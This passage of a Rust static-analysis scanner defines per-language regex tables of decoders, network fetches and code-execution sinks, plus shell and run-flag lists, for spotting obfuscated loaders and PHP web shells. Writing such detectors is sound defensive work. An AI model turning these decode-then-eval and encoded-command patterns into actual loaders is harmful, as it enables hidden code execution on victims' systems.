use super::rules::Hit;
use regex::bytes::{Regex, RegexBuilder};
use std::collections::{HashMap, HashSet};

const MAX_MARKS: usize = 50_000;
const MAX_ALIASES: usize = 32;
const MAX_ENTRIES: usize = 512;
const MAX_UPKEEP: usize = 20_000_000;
const MAX_HITS: usize = 3;
const MAX_FRAMES: usize = 64;
const MAX_WALK: usize = 16 * 1024;
const MAX_COMMENT_PREFIX: usize = 4096;
const CODE_SCORE: u32 = 50;
const WEB_SHELL_SCORE: u32 = 55;

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
enum Kind {
    Decoded,
    Fetched,
    Request,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Need {
    Nothing,
    Encoding,
    Literal,
    Url,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Policy {
    Any,
    First,
    Command,
    Receiver,
    Dynamic,
    Assign,
    Always,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Act {
    Code,
    Command,
    Load,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Place {
    Free,
    Anywhere,
    Module,
}

#[derive(Debug, Clone, Copy)]
enum Role {
    Module,
    Code,
    Command,
    Decoder { suffix: &'static str, need: Need },
}

#[derive(Debug)]
struct Source {
    pattern: &'static str,
    need: Need,
    kind: Kind,
}

#[derive(Debug)]
struct Sink {
    pattern: &'static str,
    place: Place,
    policy: Policy,
    act: Act,
    requires: &'static str,
}

#[derive(Debug)]
struct Alias {
    pattern: &'static str,
    role: Role,
}

#[derive(Debug, Clone, Copy)]
struct Syntax {
    slash: bool,
    hash: bool,
    quote_comment: bool,
    regex: bool,
    indent: bool,
    newline_ends: bool,
    bare: bool,
    kwargs: bool,
    function_vars: bool,
    long_strings: bool,
    verbatim: bool,
    dot_joins: bool,
    interpolation: u8,
    live_quotes: &'static [u8],
}

const C_LIKE: Syntax = Syntax {
    slash: true,
    hash: false,
    quote_comment: false,
    regex: false,
    indent: false,
    newline_ends: false,
    bare: false,
    kwargs: false,
    function_vars: false,
    long_strings: false,
    verbatim: false,
    dot_joins: false,
    interpolation: 0,
    live_quotes: b"",
};

#[derive(Debug)]
struct Lang {
    name: &'static str,
    exts: &'static [&'static str],
    sources: &'static [Source],
    sinks: &'static [Sink],
    aliases: &'static [Alias],
    modules: &'static [&'static str],
    through: &'static [&'static str],
    annotated: bool,
    syntax: Syntax,
}

const fn decoder(pattern: &'static str, need: Need) -> Source {
    Source { pattern, need, kind: Kind::Decoded }
}

const fn fetcher(pattern: &'static str, need: Need) -> Source {
    Source { pattern, need, kind: Kind::Fetched }
}

const fn request(pattern: &'static str) -> Source {
    Source { pattern, need: Need::Nothing, kind: Kind::Request }
}

const fn sink(pattern: &'static str, place: Place, policy: Policy, act: Act) -> Sink {
    Sink { pattern, place, policy, act, requires: "" }
}

const fn sink_if(pattern: &'static str, place: Place, policy: Policy, act: Act, requires: &'static str) -> Sink {
    Sink { pattern, place, policy, act, requires }
}

const fn alias(pattern: &'static str, role: Role) -> Alias {
    Alias { pattern, role }
}

const CHILD: &str = "child_process";

const NET_SOURCES: &[Source] = &[decoder(r"\bFromBase64String|\bFromBase64CharArray|\bFromHexString", Need::Nothing)];
const NET_SINKS: &[Sink] = &[
    sink(r"\bAssembly\.(?:Load|UnsafeLoadFrom)\b", Place::Anywhere, Policy::First, Act::Load),
    sink(r"\b(?:CurrentDomain|AppDomain)\.Load\b", Place::Anywhere, Policy::First, Act::Load),
    sink(r"\bLoadFromStream\b", Place::Anywhere, Policy::Any, Act::Load),
    sink(r"\|>\s*(?:\w+\.){0,4}Assembly\.Load\b", Place::Anywhere, Policy::Receiver, Act::Load),
    sink(r"\bProcess\.Start\b", Place::Anywhere, Policy::Command, Act::Command),
    sink(r"\bProcessStartInfo\b", Place::Anywhere, Policy::Command, Act::Command),
    sink(r"\|>\s*(?:\w+\.){0,4}Process\.Start\b", Place::Anywhere, Policy::Receiver, Act::Command),
    sink_if(r"\bFileName\s*=", Place::Anywhere, Policy::Assign, Act::Command, "ProcessStartInfo"),
    sink_if(r"\bArguments\s*=", Place::Anywhere, Policy::Assign, Act::Command, "ProcessStartInfo"),
    sink(r"\bCSharpScript\.\w+", Place::Anywhere, Policy::First, Act::Code),
    sink(r"\bAddScript\b", Place::Anywhere, Policy::First, Act::Code),
];
const NET_THROUGH: &[&str] = &[
    "GetString",
    "ToString",
    "String",
    "Trim",
    "TrimEnd",
    "TrimStart",
    "Replace",
    "Split",
    "Concat",
    "Join",
    "Format",
    "ToArray",
    "Reverse",
    "Decompress",
    "Decrypt",
    "MemoryStream",
];

static LANGS: &[Lang] = &[
    Lang {
        name: "JavaScript",
        exts: &["js", "mjs", "cjs", "jsx", "ts", "tsx", "mts", "cts", "vue", "svelte", "astro", "html", "htm", "ejs"],
        sources: &[
            decoder(
                r"\batob\b|\bunescape\b|\bBase64\.(?:decode|atob|parse)\b|\bAES\.decrypt\b|\bdecompressFrom\w+",
                Need::Nothing,
            ),
            decoder(r"\bBuffer(?:\.from)?\b", Need::Encoding),
        ],
        sinks: &[
            sink(r"\beval\b", Place::Free, Policy::First, Act::Code),
            sink(r"\b(?:window|globalThis|self|global|top)\.eval\b", Place::Anywhere, Policy::First, Act::Code),
            sink(r"\(\s*0\s*,\s*eval\s*\)", Place::Anywhere, Policy::First, Act::Code),
            sink(r"\bFunction\b", Place::Free, Policy::Any, Act::Code),
            sink(
                r"\brunIn(?:This|New)?Context\b|\bvm\.(?:compileFunction|Script)\b",
                Place::Anywhere,
                Policy::First,
                Act::Code,
            ),
            sink(r"\._compile\b", Place::Anywhere, Policy::First, Act::Code),
            sink(
                r#"\brequire\s*\(\s*['"](?:node:)?child_proces[s]['"]\s*\)\s*\.\s*(?:exec|spawn)\w*"#,
                Place::Anywhere,
                Policy::Command,
                Act::Command,
            ),
            sink(
                r"[\w$]+\s*\.\s*(?:exec|spawn)(?:File)?(?:Sync)?\b(?:\s*\))?",
                Place::Module,
                Policy::Command,
                Act::Command,
            ),
            sink_if(r"\b(?:exec|spawn)(?:File)?(?:Sync)?\b", Place::Free, Policy::Command, Act::Command, CHILD),
        ],
        aliases: &[
            alias(
                r#"([\w$]+)\s*=\s*(?:await\s+import|(?:[\w$.]+\(\s*)?require)\s*\(\s*['"](?:node:)?(?:child_proces[s]|shelljs)['"]"#,
                Role::Module,
            ),
            alias(
                r#"\bimport\s+(?:\*\s*as\s+)?([\w$]+)\s+from\s*['"](?:node:)?(?:child_proces[s]|shelljs)['"]"#,
                Role::Module,
            ),
            alias(
                r#"\{[^{}]{0,200}\b(?:exec|spawn)\w*\s*(?::|\bas\b)\s*([\w$]+)[^{}]{0,200}\}\s*(?:=\s*require\s*\(|from)\s*['"](?:node:)?child_proces[s]"#,
                Role::Command,
            ),
            alias(r"([\w$]+)\s*=\s*(?:[\w$]+\.)?promisify\s*\(\s*(?:[\w$]+\.)?exec(?:File)?\s*\)", Role::Command),
            alias(
                r"([\w$]+)\s*=\s*(?:window\.|globalThis\.)?atob\s*[;,\n]",
                Role::Decoder { suffix: "", need: Need::Nothing },
            ),
            alias(r"([\w$]+)\s*=\s*(?:window\.|globalThis\.)?eval\s*[;,\n]", Role::Code),
        ],
        modules: &[CHILD, "childProcess"],
        through: &[
            "toString",
            "trim",
            "trimStart",
            "trimEnd",
            "replace",
            "replaceAll",
            "split",
            "join",
            "reverse",
            "map",
            "slice",
            "substr",
            "substring",
            "concat",
            "from",
            "String",
            "decode",
            "Uint8Array",
            "inflate",
            "ungzip",
            "inflateSync",
            "inflateRawSync",
            "gunzipSync",
            "unzipSync",
            "brotliDecompressSync",
            "decodeURIComponent",
            "escape",
            "fromCharCode",
            "apply",
        ],
        annotated: true,
        syntax: Syntax { regex: true, newline_ends: true, interpolation: b'$', live_quotes: b"`", ..C_LIKE },
    },
    Lang {
        name: "Python",
        exts: &["py", "pyw", "pth"],
        sources: &[
            decoder(
                r"\b(?:(?:standard_|urlsafe_)?b64decode|b16decode|b32decode|b32hexdecode|b85decode|a85decode|unhexlify|a2b_\w+|decodebytes|decodestring)\b|\b(?:bytes|bytearray)\.fromhex\b",
                Need::Nothing,
            ),
            decoder(r#"\.decode\s*\(\s*['"](?:base64|hex|rot_?13)['"]\s*\)"#, Need::Nothing),
            decoder(r"\bcodecs\.decode\b", Need::Encoding),
            decoder(r"\bmarshal\.loads\b|\b(?:zlib|gzip|bz2|lzma)\.decompress\b", Need::Literal),
            fetcher(r"\burlopen\b|\b(?:requests|httpx)\.get\b", Need::Nothing),
        ],
        sinks: &[
            sink(r"\b(?:exec|eval)\b", Place::Free, Policy::First, Act::Code),
            sink(r"\b(?:builtins|__builtins__)\.(?:exec|eval)\b", Place::Anywhere, Policy::First, Act::Code),
            sink(r"\bFunctionType\b", Place::Anywhere, Policy::First, Act::Code),
            sink(
                r"\b\w+\.(?:system|popen|Popen|run|call|check_output|check_call|getoutput|getstatusoutput)\b",
                Place::Module,
                Policy::Command,
                Act::Command,
            ),
            sink(r"\b(?:Popen|check_output|check_call|getoutput)\b", Place::Free, Policy::Command, Act::Command),
        ],
        aliases: &[
            alias(r"\b(?:os|subprocess)\s+as\s+(\w+)", Role::Module),
            alias(r"\b(?:run|call|Popen|check_output|check_call|system|popen|getoutput)\s+as\s+(\w+)", Role::Command),
            alias(r"\bfrom\s+subprocess\s+import\s[^\n]{0,200}\b(run|call)\b", Role::Command),
            alias(r"\bfrom\s+os\s+import\s[^\n]{0,200}\b(system|popen)\b", Role::Command),
            alias(
                r"\b(?:\w*b64decode|b\d\ddecode|a85decode|unhexlify)\s+as\s+(\w+)",
                Role::Decoder { suffix: "", need: Need::Nothing },
            ),
            alias(
                r"(\w+)[ \t]*=[ \t]*(?:\w+\.)?(?:\w*b64decode|b\d\ddecode|a85decode|unhexlify)[ \t\r]*(?:[;\n#]|$)",
                Role::Decoder { suffix: "", need: Need::Nothing },
            ),
            alias(
                r"\b(?:marshal|zlib|gzip|bz2|lzma)\s+as\s+(\w+)",
                Role::Decoder { suffix: r"\.(?:loads|decompress)", need: Need::Literal },
            ),
            alias(r"\bcodecs\s+as\s+(\w+)", Role::Decoder { suffix: r"\.decode", need: Need::Encoding }),
            alias(r"\b(?:exec|eval)\s+as\s+(\w+)", Role::Code),
            alias(r"(\w+)[ \t]*=[ \t]*(?:builtins\.)?(?:exec|eval)[ \t\r]*(?:[;\n#]|$)", Role::Code),
        ],
        modules: &["os", "subprocess", "commands"],
        through: &[
            "decode",
            "encode",
            "str",
            "bytes",
            "bytearray",
            "compile",
            "decompress",
            "strip",
            "lstrip",
            "rstrip",
            "replace",
            "join",
            "split",
            "splitlines",
            "read",
            "text",
            "content",
            "translate",
            "reversed",
            "memoryview",
            "BytesIO",
            "StringIO",
            "dedent",
            "format",
        ],
        annotated: true,
        syntax: Syntax {
            slash: false,
            hash: true,
            indent: true,
            newline_ends: true,
            kwargs: true,
            function_vars: true,
            ..C_LIKE
        },
    },
    Lang {
        name: "PHP",
        exts: &["php", "phtml", "php5", "php7"],
        sources: &[
            decoder(
                r"(?i)\b(?:base64_decode|hex2bin|convert_uudecode|str_rot13|gzinflate|gzuncompress|gzdecode)\b",
                Need::Nothing,
            ),
            decoder(r"(?i)\bpack\b", Need::Encoding),
            fetcher(r"(?i)\bfile_get_contents\b", Need::Url),
            request(r"\$_(?:GET|POST|REQUEST|COOKIE)\b"),
            request(r#"\$_SERVER\s*\[\s*['"]HTTP_\w+['"]\s*\]"#),
            request(r#"(?i)\bfile_get_contents\s*\(\s*['"]php://inpu[t]['"]\s*\)"#),
        ],
        sinks: &[
            sink(r"(?i)\b(?:eval|assert|call_user_func(?:_array)?)\b", Place::Free, Policy::First, Act::Code),
            sink(r"(?i)\bcreate_function\b", Place::Free, Policy::Any, Act::Code),
            sink(
                r"(?i)\b(?:system|exec|shell_exec|passthru|popen|proc_open|pcntl_exec)\b",
                Place::Free,
                Policy::Command,
                Act::Command,
            ),
            sink(
                r"\$_(?:GET|POST|REQUEST|COOKIE)\s*\[[^\]\n]{1,40}\]\s*\(",
                Place::Anywhere,
                Policy::Always,
                Act::Code,
            ),
            sink(r"\$[A-Za-z_]\w*\s*\(", Place::Anywhere, Policy::Dynamic, Act::Code),
        ],
        aliases: &[],
        modules: &[],
        through: &[
            "trim",
            "rtrim",
            "ltrim",
            "strrev",
            "str_replace",
            "substr",
            "implode",
            "explode",
            "join",
            "strval",
            "urldecode",
            "rawurldecode",
            "stripslashes",
            "stripcslashes",
            "html_entity_decode",
            "mb_convert_encoding",
            "iconv",
            "sprintf",
        ],
        annotated: false,
        syntax: Syntax {
            hash: true,
            function_vars: true,
            long_strings: true,
            dot_joins: true,
            interpolation: b'$',
            live_quotes: b"\"",
            ..C_LIKE
        },
    },
    Lang {
        name: "Ruby",
        exts: &["rb", "rake", "gemspec", "ru"],
        sources: &[
            decoder(
                r"\bBase64\.(?:strict_|urlsafe_)?decode64\b|\bZlib(?:::Inflate)?\.(?:inflate|gunzip)\b",
                Need::Nothing,
            ),
            decoder(r#"\.unpack1?[ (]{1,3}['"]m0?['"]\)?|\.pack[ (]{1,3}['"]H\*['"]\)?"#, Need::Nothing),
            fetcher(
                r"\bNet::HTTP\.get\b|\bURI\.open\b|\b(?:HTTParty|Faraday|RestClient)\.get\b|\bURI(?:\.parse)?\([^()\n]{0,300}\)\.(?:open|read)\b",
                Need::Nothing,
            ),
            fetcher(r"\bopen\b", Need::Url),
        ],
        sinks: &[
            sink(r"\beval\b", Place::Free, Policy::First, Act::Code),
            sink(r"\b(?:instance_eval|class_eval|module_eval)\b", Place::Anywhere, Policy::First, Act::Code),
            sink(r"\b(?:Kernel|binding|TOPLEVEL_BINDING|Object)\.eval\b", Place::Anywhere, Policy::First, Act::Code),
            sink(r"\b(?:system|exec|spawn)\b", Place::Free, Policy::Command, Act::Command),
            sink(
                r"\bKernel\.(?:system|exec|spawn)\b|\bIO\.popen\b|\bOpen3\.\w+",
                Place::Anywhere,
                Policy::Command,
                Act::Command,
            ),
        ],
        aliases: &[],
        modules: &[],
        through: &[
            "read",
            "body",
            "to_s",
            "strip",
            "chomp",
            "force_encoding",
            "encode",
            "gsub",
            "sub",
            "tr",
            "reverse",
            "join",
            "first",
            "split",
            "dup",
            "freeze",
            "inflate",
            "gunzip",
        ],
        annotated: false,
        syntax: Syntax {
            slash: false,
            hash: true,
            indent: true,
            newline_ends: true,
            bare: true,
            function_vars: true,
            long_strings: true,
            interpolation: b'#',
            live_quotes: b"\"",
            ..C_LIKE
        },
    },
    Lang {
        name: "Java/Kotlin/Groovy/Scala",
        exts: &["java", "kt", "kts", "groovy", "gradle", "scala", "sc"],
        sources: &[
            decoder(
                r"\bBase64\s*\.\s*get(?:Url|Mime)?Decoder\s*(?:\(\s*\))?\s*\.\s*decode\b|\bBase64\s*\.\s*(?:(?:Default|UrlSafe|Mime)\s*\.\s*)?decode(?:Base64)?\b|\bparse(?:Base64|Hex)Binary\b|\bdecodeHex\b|\bparseHex\b|\bdecodeBuffer\b",
                Need::Nothing,
            ),
            decoder(r"\.decode(?:Base64|Hex)\s*\(\s*\)", Need::Nothing),
        ],
        sinks: &[
            sink(
                r"\bgetRuntime\s*(?:\(\s*\))?\s*\.\s*exec\b|\bProcessBuilder\b",
                Place::Anywhere,
                Policy::Command,
                Act::Command,
            ),
            sink(r"\b\w+\s*\.\s*exec\b", Place::Module, Policy::Command, Act::Command),
            sink(r"\.execute\s*\(\s*\)", Place::Anywhere, Policy::Receiver, Act::Command),
            sink(r"\bdefineClass\b", Place::Anywhere, Policy::Any, Act::Load),
            sink(
                r"\bGroovyShell\s*\([^()\n]{0,80}\)\s*\.\s*(?:evaluate|parse)\b|\bEval\.me\b|\b(?:\w*[eE]ngine|shell)\s*\.\s*(?:eval|evaluate)\b",
                Place::Anywhere,
                Policy::First,
                Act::Code,
            ),
        ],
        aliases: &[
            alias(r"(\w+)\s*(?::\s*\w+\s*)?=\s*Runtime\s*\.\s*getRuntime\b", Role::Module),
            alias(
                r"(\w+)\s*(?::\s*[\w.]+\s*)?=\s*(?:java\.util\.)?Base64\s*\.\s*get\w*Decoder\s*(?:\(\s*\))?\s*[;\n]",
                Role::Decoder { suffix: r"\s*\.\s*decode", need: Need::Nothing },
            ),
        ],
        modules: &[],
        through: &[
            "String",
            "toString",
            "trim",
            "strip",
            "split",
            "concat",
            "replace",
            "decode",
            "decodeToString",
            "toByteArray",
            "getBytes",
            "arrayOf",
            "listOf",
            "asList",
            "of",
            "toTypedArray",
            "valueOf",
            "wrap",
            "tokenize",
            "toList",
            "reversed",
            "Array",
            "Seq",
            "List",
        ],
        annotated: true,
        syntax: Syntax { newline_ends: true, interpolation: b'$', live_quotes: b"\"", ..C_LIKE },
    },
    Lang {
        name: "C#/F#",
        exts: &["cs", "csx", "fs", "fsx"],
        sources: NET_SOURCES,
        sinks: NET_SINKS,
        aliases: &[],
        modules: &[],
        through: NET_THROUGH,
        annotated: true,
        syntax: Syntax { newline_ends: true, bare: true, verbatim: true, ..C_LIKE },
    },
    Lang {
        name: "Visual Basic",
        exts: &["vb"],
        sources: NET_SOURCES,
        sinks: NET_SINKS,
        aliases: &[],
        modules: &[],
        through: NET_THROUGH,
        annotated: false,
        syntax: Syntax { slash: false, quote_comment: true, newline_ends: true, verbatim: true, ..C_LIKE },
    },
    Lang {
        name: "Go",
        exts: &["go"],
        sources: &[decoder(r"\bDecodeString\b", Need::Nothing)],
        sinks: &[
            sink(r"\b\w+\.Command\b", Place::Module, Policy::Command, Act::Command),
            sink(
                r"\b\w+\.CommandContext\s*\(\s*[\w.]{1,60}(?:\([^()\n]{0,60}\))?\s*,",
                Place::Module,
                Policy::Command,
                Act::Command,
            ),
            sink(r"\bsyscall\.Exec\b", Place::Anywhere, Policy::Command, Act::Command),
        ],
        aliases: &[alias(r#"(\w+)[ \t]+"os/exec""#, Role::Module)],
        modules: &["exec"],
        through: &[
            "string",
            "String",
            "byte",
            "TrimSpace",
            "Trim",
            "Fields",
            "Split",
            "Replace",
            "ReplaceAll",
            "Join",
            "append",
        ],
        annotated: false,
        syntax: Syntax { newline_ends: true, ..C_LIKE },
    },
    Lang {
        name: "Dart",
        exts: &["dart"],
        sources: &[decoder(
            r"\bbase64(?:Url)?\.decode\b|\bbase64(?:Url)?Decode\b|\bBase64(?:Decoder|Codec)\s*\(\s*\)\s*\.\s*(?:convert|decode)\b",
            Need::Nothing,
        )],
        sinks: &[sink(r"\bProcess\.(?:run|runSync|start)\b", Place::Anywhere, Policy::Command, Act::Command)],
        aliases: &[],
        modules: &[],
        through: &[
            "decode",
            "fromCharCodes",
            "trim",
            "split",
            "toString",
            "convert",
            "join",
            "replaceAll",
            "first",
            "String",
            "toList",
        ],
        annotated: false,
        syntax: Syntax { interpolation: b'$', live_quotes: b"\"'", ..C_LIKE },
    },
];

const PARSERS: &[&[u8]] = &[b"json", b"JSON", b"jsonc", b"yaml", b"YAML", b"jwt", b"JWT", b"Json"];
const GROUPING: &[&[u8]] =
    &[b"return", b"await", b"yield", b"else", b"and", b"or", b"not", b"in", b"if", b"unless", b"throw", b"new"];
const SKIPS_NEXT: &[&[u8]] = &[b"if", b"unless", b"not", b"typeof", b"instanceof", b"is", b"in"];
const TESTS: &[&[u8]] = &[b"in", b"is", b"instanceof"];
const CONTROL: &[&[u8]] = &[
    b"if",
    b"for",
    b"while",
    b"switch",
    b"catch",
    b"with",
    b"foreach",
    b"using",
    b"lock",
    b"synchronized",
    b"when",
    b"elseif",
    b"match",
];
const DEFINES: &[&[u8]] = &[b"function", b"def", b"fn", b"func", b"fun", b"class"];
const ENCODINGS: &[&str] = &["base64", "base64url", "hex", "rot13", "rot_13", "h*"];
const SHELLS: &[&str] = &["sh", "bash", "zsh", "dash", "cmd", "powershell", "pwsh"];
const INTERPRETERS: &[&str] = &["python", "python3", "node", "ruby", "perl", "php", "osascript"];
const RUN_FLAGS: &[&str] = &["-c", "/c", "/k", "-lc", "-ec", "-e", "-command", "-enc", "-encodedcommand"];

fn is_word(b: u8) -> bool {
    b.is_ascii_alphanumeric() || matches!(b, b'_' | b'$') || b >= 0x80
}

fn word_end(data: &[u8], mut i: usize) -> usize {
    while i < data.len() && is_word(data[i]) {
        i += 1;
    }
    i
}

fn word_start(data: &[u8], mut end: usize) -> usize {
    while end > 0 && is_word(data[end - 1]) {
        end -= 1;
    }
    end
}

fn skip_space(data: &[u8], mut i: usize) -> usize {
    while i < data.len() && data[i].is_ascii_whitespace() {
        i += 1;
    }
    i
}

fn back_space(data: &[u8], end: usize, newlines: bool) -> usize {
    let floor = end.saturating_sub(256);
    let mut e = end;
    while e > floor && (matches!(data[e - 1], b' ' | b'\t') || (newlines && data[e - 1].is_ascii_whitespace())) {
        e -= 1;
    }
    e
}

fn opening(data: &[u8], close: usize, limit: usize) -> Option<usize> {
    let floor = close.saturating_sub(limit);
    let mut depth = 0usize;
    for i in (floor..=close).rev() {
        match data[i] {
            b')' => depth += 1,
            b'(' => {
                depth -= 1;
                if depth == 0 {
                    return Some(i);
                }
            }
            _ => {}
        }
    }
    None
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
struct Flow {
    kind: Kind,
    lead: bool,
}

fn stronger(a: Option<Flow>, b: Option<Flow>) -> Option<Flow> {
    match (a, b) {
        (Some(x), Some(y)) => Some(Flow { kind: x.kind.max(y.kind), lead: x.lead || y.lead }),
        (x, y) => x.or(y),
    }
}

#[derive(Debug, Clone, Copy)]
struct Mark {
    start: usize,
    end: usize,
    need: Need,
    kind: Kind,
}

#[derive(Debug, Clone, Copy)]
struct Call {
    start: usize,
    end: usize,
    policy: Policy,
    act: Act,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Shape {
    Open,
    Source(Kind, Need),
    Closed,
    Index,
}

#[derive(Debug, Clone, Copy)]
struct Frame {
    shape: Shape,
    receiver: Option<Flow>,
    value: Option<Flow>,
    held: Option<Flow>,
    lead: bool,
    started: bool,
    literal: bool,
    url: bool,
    encoding: bool,
    encodes: bool,
    muted: bool,
}

impl Frame {
    fn new(shape: Shape) -> Self {
        Self {
            shape,
            receiver: None,
            value: None,
            held: None,
            lead: false,
            started: false,
            literal: false,
            url: false,
            encoding: false,
            encodes: false,
            muted: false,
        }
    }

    fn result(&self) -> Option<Flow> {
        match self.shape {
            Shape::Open if self.encodes && self.encoding => None,
            Shape::Open => stronger(self.held, self.receiver),
            Shape::Closed => None,
            Shape::Index => self.receiver,
            Shape::Source(kind, need) => {
                let met = match need {
                    Need::Nothing => true,
                    Need::Encoding => self.encoding,
                    Need::Literal => self.literal,
                    Need::Url => self.url,
                };
                if met {
                    stronger(Some(Flow { kind, lead: self.lead }), self.held)
                } else {
                    self.held
                }
            }
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Program {
    None,
    Shell,
    Interpreter,
    Ready,
    Other,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Mode {
    Assign,
    Call { first: bool },
    Inside,
    Bare,
    Until(usize),
}

#[derive(Debug)]
struct Entry {
    depth: usize,
    level: usize,
    block: u32,
    flow: Option<Flow>,
}

#[derive(Debug, Default)]
struct Env<'a> {
    names: HashMap<&'a [u8], Vec<Entry>>,
    live: usize,
    upkeep: usize,
    deepest: usize,
    arrows: Vec<(&'a [u8], usize)>,
}

impl<'a> Env<'a> {
    fn get(&self, name: &[u8], at: usize) -> Option<Flow> {
        if self.live == 0 {
            return None;
        }
        let flow = self.names.get(name)?.last()?.flow?;
        (!self.arrows.iter().any(|(n, until)| at < *until && *n == name)).then_some(flow)
    }

    fn put(&mut self, name: &'a [u8], entry: Entry) {
        if name.is_empty() || self.live >= MAX_ENTRIES || self.upkeep >= MAX_UPKEEP {
            return;
        }
        self.upkeep += 1;
        self.deepest = self.deepest.max(entry.depth);
        let list = self.names.entry(name).or_default();
        let at = list.partition_point(|e| e.depth < entry.depth);
        if list.get(at).is_some_and(|e| e.depth == entry.depth) {
            list[at] = entry;
        } else {
            list.insert(at, entry);
            self.live += 1;
        }
    }

    fn leave(&mut self, depth: usize) {
        if self.live == 0 || self.deepest <= depth {
            return;
        }
        self.upkeep += self.live;
        self.names.retain(|_, list| {
            list.retain(|e| e.depth <= depth);
            !list.is_empty()
        });
        self.live = self.names.values().map(Vec::len).sum();
        self.deepest = self.names.values().flatten().map(|e| e.depth).max().unwrap_or(0);
    }

    fn clear(&mut self, name: &[u8]) {
        if let Some(list) = self.names.get_mut(name) {
            if list.pop().is_some() {
                self.live -= 1;
            }
            if list.is_empty() {
                self.names.remove(name);
            }
        }
    }
}

struct Walker<'a, 'r> {
    lang: &'static Lang,
    through: &'r HashSet<&'static [u8]>,
    data: &'a [u8],
    marks: &'r [Mark],
    budget: usize,
}

impl<'a> Walker<'a, '_> {
    fn mark_at(&self, at: usize) -> Option<Mark> {
        self.marks.binary_search_by_key(&at, |m| m.start).ok().map(|i| self.marks[i])
    }

    fn string_end(&mut self, at: usize, limit: usize) -> (usize, usize, usize) {
        let d = self.data;
        let q = d[at];
        let raw = at > 0 && d[at - 1] == b'@' && self.lang.syntax.verbatim;
        let escapes = !raw && !self.lang.syntax.quote_comment;
        let triple = d[at..].starts_with(&[q, q, q]) && q != b'`';
        let mut i = if triple { at + 3 } else { at + 1 };
        let from = i;
        while i < limit {
            let b = d[i];
            if b == b'\\' && escapes {
                i += 2;
                continue;
            }
            if triple {
                if d[i..].starts_with(&[q, q, q]) {
                    self.budget = self.budget.saturating_sub(i - at);
                    return (from, i, i + 3);
                }
            } else if b == q {
                self.budget = self.budget.saturating_sub(i - at);
                return (from, i, i + 1);
            } else if b == b'\n' && q != b'`' && !raw && !self.lang.syntax.long_strings {
                break;
            }
            i += 1;
        }
        let end = i.min(limit);
        self.budget = self.budget.saturating_sub(end - at);
        (from.min(end), end, end)
    }

    fn regex_end(&self, at: usize, limit: usize) -> Option<usize> {
        let (mut i, mut class) = (at + 1, false);
        let limit = limit.min(at + 2048);
        while i < limit {
            match self.data[i] {
                b'\\' => i += 1,
                b'[' => class = true,
                b']' => class = false,
                b'/' if !class => return Some(i + 1),
                b'\n' => return None,
                _ => {}
            }
            i += 1;
        }
        None
    }

    fn path_flow(&self, env: &Env<'a>, at: usize) -> Option<(Flow, usize)> {
        if env.live == 0 {
            return None;
        }
        let d = self.data;
        let first = word_end(d, if d[at] == b'@' { at + 1 } else { at });
        let mut ends = [first; 3];
        let mut n = 1;
        while n < 3 {
            let e = ends[n - 1];
            let next = if d[e..].starts_with(b"->") {
                e + 2
            } else if d.get(e) == Some(&b'.') {
                e + 1
            } else {
                break;
            };
            let stop = word_end(d, next);
            if stop == next {
                break;
            }
            ends[n] = stop;
            n += 1;
        }
        ends[..n].iter().rev().find_map(|&e| env.get(&d[at..e], at).map(|f| (f, e)))
    }

    fn inside_string(&self, env: &Env<'a>, from: usize, to: usize) -> Option<(Flow, bool)> {
        let sign = self.lang.syntax.interpolation;
        let d = self.data;
        let mut i = from;
        while i < to {
            if d[i] == b'\\' {
                i += 2;
                continue;
            }
            if d[i] != sign {
                i += 1;
                continue;
            }
            let head = d[from..i].iter().all(|b| b.is_ascii_whitespace() || *b == b'{');
            if let Some(m) = self.mark_at(i).filter(|m| m.kind == Kind::Request) {
                return Some((Flow { kind: m.kind, lead: true }, head));
            }
            let braced = d.get(i + 1) == Some(&b'{');
            let php = self.lang.syntax.dot_joins;
            let at = match (sign, braced, php) {
                (b'#', false, _) => {
                    i += 1;
                    continue;
                }
                (_, true, _) => i + 2,
                (_, false, true) => i,
                _ if self.lang.syntax.regex => {
                    i += 1;
                    continue;
                }
                _ => i + 1,
            };
            if at < to && (is_word(d[at]) || d[at] == b'@') {
                if let Some((flow, end)) = self.path_flow(env, at) {
                    let plain = if braced { d.get(end) == Some(&b'}') } else { !d[end..].starts_with(b"->") };
                    if plain && end <= to {
                        return Some((flow, head));
                    }
                }
            }
            i = at.max(i + 1);
        }
        None
    }

    fn classify(program: Program, text: &[u8]) -> Program {
        let text = String::from_utf8_lossy(&text[..text.len().min(200)]).to_ascii_lowercase();
        let mut now = program;
        for (i, word) in text.split_whitespace().take(12).enumerate() {
            let base = word.rsplit(['/', '\\']).next().unwrap_or(word);
            let base = base.strip_suffix(".exe").unwrap_or(base);
            now = match now {
                Program::None if RUN_FLAGS.contains(&word) => Program::Ready,
                Program::None if i == 0 && SHELLS.contains(&base) => Program::Shell,
                Program::None if i == 0 && INTERPRETERS.contains(&base) => Program::Interpreter,
                Program::None => Program::Other,
                Program::Shell | Program::Interpreter if RUN_FLAGS.contains(&word) => Program::Ready,
                same => same,
            };
        }
        now
    }

    fn leads(program: Program, commas: usize) -> bool {
        match program {
            Program::None => commas == 0,
            Program::Shell => commas <= 1,
            Program::Interpreter => commas == 0,
            Program::Ready => true,
            Program::Other => false,
        }
    }

    fn settle(&self, frame: &mut Frame, at: usize) {
        let Some(v) = frame.value.take() else { return };
        let rest = &self.data[at.min(self.data.len())..];
        let two = &rest[..rest.len().min(2)];
        let dropped = match rest.first() {
            Some(b'=') => two == b"==",
            Some(b'!') => two == b"!=",
            Some(b'<') => two != b"<<",
            Some(b'>') => two != b">>",
            Some(b'&') => two == b"&&",
            Some(b'?') => two != b"??" && two != b"?:" && two != b"?.",
            Some(b) if is_word(*b) => TESTS.contains(&&rest[..word_end(rest, 0)]),
            _ => false,
        };
        if !dropped && !frame.muted {
            frame.held = stronger(frame.held, Some(v));
        }
    }

    fn line_goes_on(&self, last: u8, at: usize) -> bool {
        if matches!(
            last,
            b'=' | b'+' | b'-' | b'*' | b'/' | b'%' | b'&' | b'|' | b'^' | b'?' | b':' | b',' | b'.' | b'(' | b'\\'
        ) {
            return true;
        }
